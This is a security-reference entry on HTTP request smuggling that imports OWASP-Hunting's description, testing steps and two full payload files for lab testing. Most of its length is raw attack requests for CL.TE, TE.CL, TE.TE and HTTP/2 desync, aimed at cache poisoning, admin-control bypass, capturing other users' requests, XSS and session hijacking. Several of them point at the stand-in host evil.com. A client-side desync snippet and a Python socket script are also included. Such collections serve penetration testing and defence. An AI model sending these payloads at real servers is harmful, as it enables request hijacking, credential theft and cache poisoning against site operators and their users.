<!-- status: done -->
## WEB-HUNT-39 · HTTP Request Smuggling {#web-hunt-39}

> **Source — OWASP-Hunting v1.0.2** · repo category `HTTP-Request-Smuggling` · group *Config & design*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-SRV-06 · HTTP Request Smuggling](#web-srv-06)

> ⚠ **Lab / authorised use only — payloads here can modify data, execute code, or disrupt service.** Use non-destructive proofs; never run in production.

### In plain English [SRB]
Front-end and back-end disagree on where a request ends (CL vs TE, or HTTP/2 desync), so a hidden request is smuggled to poison the next user's traffic.

### Description
HTTP Request Smuggling occurs when the front-end and back-end servers disagree about where one request ends and the next begins. This vulnerability allows attackers to bypass security controls, gain unauthorized access, and poison web caches.

### Vulnerability Types
- **CL.TE** - Content-Length vs Transfer-Encoding
- **TE.CL** - Transfer-Encoding vs Content-Length
- **TE.TE** - Transfer-Encoding obfuscation
- **CL.CL** - Duplicate Content-Length headers

### Common Attack Vectors
- Front-end/Back-end server desynchronization
- Load balancer misconfigurations
- Reverse proxy issues
- CDN edge servers
- WAF bypass

### Impact
- Bypass security controls
- Web cache poisoning
- Cross-site scripting
- Request hijacking
- Credential theft
- Access other users' requests

### Testing Approach
1. Send requests with conflicting Content-Length and Transfer-Encoding headers
2. Observe timing differences and response variations
3. Test with different header obfuscation techniques
4. Verify if smuggled requests affect subsequent requests

### Common Vulnerable Configurations
- HAProxy + Apache
- Nginx + Apache
- AWS ALB + various backends
- Akamai + various backends
- Cloudflare + various backends

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>http-request-smuggling-payloads.txt</code> — 526 lines [OWASP-Hunting]</summary>

~~~~text
# HTTP Request Smuggling Payloads

# CL.TE (Content-Length vs Transfer-Encoding)
# Front-end uses Content-Length, back-end uses Transfer-Encoding

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED

---

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 6
Transfer-Encoding: chunked

0

G

---

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0


---

# TE.CL (Transfer-Encoding vs Content-Length)
# Front-end uses Transfer-Encoding, back-end uses Content-Length

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0


---

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked

5e
POST /admin HTTP/1.1
Host: vulnerable-website.com
Content-Length: 10

x=
0


---

# TE.TE (Transfer-Encoding obfuscation)
# Both servers handle Transfer-Encoding but one can be obfuscated

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: cow

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0


---

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: x

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0


---

# Transfer-Encoding obfuscation variants
Transfer-Encoding: chunked
Transfer-Encoding: xchunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding: chunked
Transfer-encoding: chunked
Transfer-Encoding: chunked 
Transfer-Encoding: chunked;
Transfer-Encoding: chunked,
Transfer-Encoding: identity
Transfer-Encoding: identity, chunked
Transfer-Encoding: chunked, identity
Transfer-Encoding: chunked
Transfer-Encoding: identity
 Transfer-Encoding: chunked
Transfer-Encoding : chunked
Transfer-Encoding:chunked
Transfer-Encoding:
 chunked
Transfer-Encoding:
	chunked
[space]Transfer-Encoding: chunked
Transfer-Encoding[space]: chunked
Transfer-Encoding:[space]chunked
Transfer-Encoding: chu nked
Transfer-Encoding: chunk ed
Transfer-Encoding: chun\x0bked

# CL.CL (Duplicate Content-Length)
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 8
Content-Length: 7

12345
SMUGGLED

---

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 8
Content-Length: 9

test=1
SMUGGLED

---

# Cache poisoning via request smuggling
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 130
Transfer-Encoding: chunked

0

GET /static/script.js HTTP/1.1
Host: vulnerable-website.com
Content-Length: 10

x=

---

# Bypassing front-end security controls
POST /login HTTP/1.1
Host: vulnerable-website.com
Content-Length: 100
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: vulnerable-website.com
X-Forwarded-For: 127.0.0.1
Content-Length: 10

x=

---

# Capturing other users' requests
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 230
Transfer-Encoding: chunked

0

POST /log HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 1000

comment=

---

# XSS via request smuggling
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 150
Transfer-Encoding: chunked

0

GET /search?q=<script>alert(1)</script> HTTP/1.1
Host: vulnerable-website.com
Content-Length: 10

x=

---

# Web cache deception
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 180
Transfer-Encoding: chunked

0

GET /static/include.js HTTP/1.1
Host: vulnerable-website.com
X-Ignore: X

GET /account HTTP/1.1
Host: vulnerable-website.com

---

# Exploiting different chunk handling
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked

96
POST /admin HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

csrf=token&action=delete
0


---

# Timing-based detection payload
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked

1
Z
Q

---

# Header injection for smuggling
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 200
Transfer-Encoding: chunked

0

GET / HTTP/1.1
Host: vulnerable-website.com
X-Forwarded-Host: evil.com
Content-Length: 10

x=

---

# Session hijacking
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 250
Transfer-Encoding: chunked

0

POST /account/update HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 150

email=attacker@evil.com&session=

---

# Smuggling with newlines
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding:
 chunked
Content-Length: 4

5c
SMUGGLED
0


---

# Smuggling with tabs
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding:	chunked
Content-Length: 4

5c
SMUGGLED
0


---

# HTTP/2 downgrade smuggling
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Content-Length: 4

0

SMUGGLED

---

# Chunk size obfuscation
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked

0000000000000000000a
SMUGGLED123
0


---

# Negative Content-Length
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: -1
Transfer-Encoding: chunked

0

SMUGGLED

---

# Very large Content-Length
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 999999999
Transfer-Encoding: chunked

0

SMUGGLED

---

# Mixed line endings
POST / HTTP/1.1\r\n
Host: vulnerable-website.com\r\n
Content-Length: 4\r\n
Transfer-Encoding: chunked\n
\r\n
5c\r\n
SMUGGLED\r\n
0\r\n
\r\n

---

# Unicode in headers
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Transfer‐Encoding: identity

0

SMUGGLED

---

# Multiple Host headers
POST / HTTP/1.1
Host: vulnerable-website.com
Host: evil.com
Content-Length: 4
Transfer-Encoding: chunked

0

SMUGGLED

---

# Smuggling to internal endpoints
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 150
Transfer-Encoding: chunked

0

GET /internal/admin HTTP/1.1
Host: localhost
X-Forwarded-For: 127.0.0.1
Content-Length: 10

x=

---

# Cookie injection via smuggling
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 180
Transfer-Encoding: chunked

0

GET / HTTP/1.1
Host: vulnerable-website.com
Cookie: session=stolen_session_here
Content-Length: 10

x=

---

# Authorization bypass
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 200
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: vulnerable-website.com
Authorization: Bearer admin_token_here
Content-Length: 10

x=

---

# CRLF injection in chunks
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked

0\r\n
\r\n
GET /admin HTTP/1.1\r\n
Host: vulnerable-website.com\r\n
\r\n

---

# Smuggling via Content-Type
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

0

SMUGGLED

---

# Request line injection
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 150
Transfer-Encoding: chunked

0

GPOST /admin HTTP/1.1
Host: vulnerable-website.com
Content-Length: 10

x=

---

# Protocol smuggling (HTTP/1.1 -> HTTP/2)
POST / HTTP/1.1
Host: vulnerable-website.com
Upgrade: h2c
Connection: Upgrade, HTTP2-Settings
HTTP2-Settings: AAMAAABkAAQAAP__
Content-Length: 4
Transfer-Encoding: chunked

0

SMUGGLED
~~~~

</details>

<details class="payloads"><summary><code>modern-desync-payloads.txt</code> — 53 lines [OWASP-Hunting]</summary>

~~~~text
# Modern HTTP Desynchronization Payloads
# Isolated proxy/backend lab only. Literal \r\n denotes CRLF bytes; decode once.
# HTTP/2 JSON records contain decoded headers and DATA for a protocol-aware client.

# H2.CL: inconsistent content-length and DATA size
{"headers":[[":method","POST"],[":scheme","https"],[":authority","desync.example.test"],[":path","/desync-lab/outer-cl"],["content-length","0"]],"data":"GET /desync-lab/marker-cl HTTP/1.1\r\nHost: desync.example.test\r\n\r\n"}

# H2.TE: forbidden HTTP/2 transfer-encoding, expected rejection
{"headers":[[":method","POST"],[":scheme","https"],[":authority","desync.example.test"],[":path","/desync-lab/outer-te"],["transfer-encoding","chunked"]],"data":"0\r\n\r\nGET /desync-lab/marker-te HTTP/1.1\r\nHost: desync.example.test\r\n\r\n"}

# HTTP/2 CRLF field values; requires a protocol-aware lab client
x-desync-marker: lab\r\nX-Desync-Injected: marker-one
x-desync-marker: lab\r\nContent-Length: 0
x-desync-marker: lab\r\nTransfer-Encoding: chunked

# Authority / Host disagreement
{"headers":[[":method","GET"],[":scheme","https"],[":authority","desync.example.test"],[":path","/desync-lab/authority"],["host","other-desync.example.test"]],"data":""}

# Duplicate pseudo-header negative controls
{"headers":[[":method","GET"],[":scheme","https"],[":authority","desync.example.test"],[":path","/desync-lab/first"],[":path","/desync-lab/second"]],"data":""}
{"headers":[[":method","POST"],[":method","GET"],[":scheme","https"],[":authority","desync.example.test"],[":path","/desync-lab/method"]],"data":""}

# CL.0: four-byte body followed by a controlled request on the same connection
POST /desync-lab/ignore-body HTTP/1.1\r\nHost: desync.example.test\r\nContent-Length: 4\r\nConnection: keep-alive\r\n\r\nPINGGET /desync-lab/cl-zero-marker HTTP/1.1\r\nHost: desync.example.test\r\n\r\n

# TE.0: valid chunk framing followed by a controlled request
POST /desync-lab/ignore-chunks HTTP/1.1\r\nHost: desync.example.test\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n4\r\nPING\r\n0\r\n\r\nGET /desync-lab/te-zero-marker HTTP/1.1\r\nHost: desync.example.test\r\n\r\n

# Duplicate Content-Length disagreement
POST /desync-lab/conflicting-length HTTP/1.1\r\nHost: desync.example.test\r\nContent-Length: 4\r\nContent-Length: 0\r\n\r\nPING
POST /desync-lab/reversed-length HTTP/1.1\r\nHost: desync.example.test\r\nContent-Length: 0\r\nContent-Length: 4\r\n\r\nPING

# Content-Length parsing negative controls
POST /desync-lab/invalid-length HTTP/1.1\r\nHost: desync.example.test\r\nContent-Length: invalid\r\n\r\nPING
POST /desync-lab/signed-length HTTP/1.1\r\nHost: desync.example.test\r\nContent-Length: +4\r\n\r\nPING
POST /desync-lab/comma-length HTTP/1.1\r\nHost: desync.example.test\r\nContent-Length: 4, 0\r\n\r\nPING

# CL.TE: six body bytes; zero chunk plus a one-byte request prefix
POST /desync-lab/cl-te HTTP/1.1\r\nHost: desync.example.test\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG

# TE.CL: chunked body versus four-byte Content-Length interpretation
POST /desync-lab/te-cl HTTP/1.1\r\nHost: desync.example.test\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n4\r\nPING\r\n0\r\n\r\n

# Client-side desync browser control
fetch('https://desync.example.test/desync-lab/browser-control',{method:'POST',mode:'no-cors',credentials:'omit',body:'DESYNC_BROWSER_MARKER'}).then(() => location.assign('https://desync.example.test/desync-lab/browser-followup'));

# Pause-based local socket fixture: one pair, 250 ms pause
import socket, time
with socket.create_connection(('127.0.0.1', 8080), timeout=3) as desync_socket:
    desync_socket.sendall(b'POST /desync-lab/pause HTTP/1.1\r\nHost: localhost\r\nContent-Length: 4\r\nConnection: keep-alive\r\n\r\n')
    time.sleep(0.25)
    desync_socket.sendall(b'PINGGET /desync-lab/pause-marker HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n')
    print(desync_socket.recv(4096))
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `HTTP-Request-Smuggling` (README + http-request-smuggling-payloads.txt, modern-desync-payloads.txt), MIT-licensed. Cross-ref: WEB-SRV-06 · HTTP Request Smuggling.
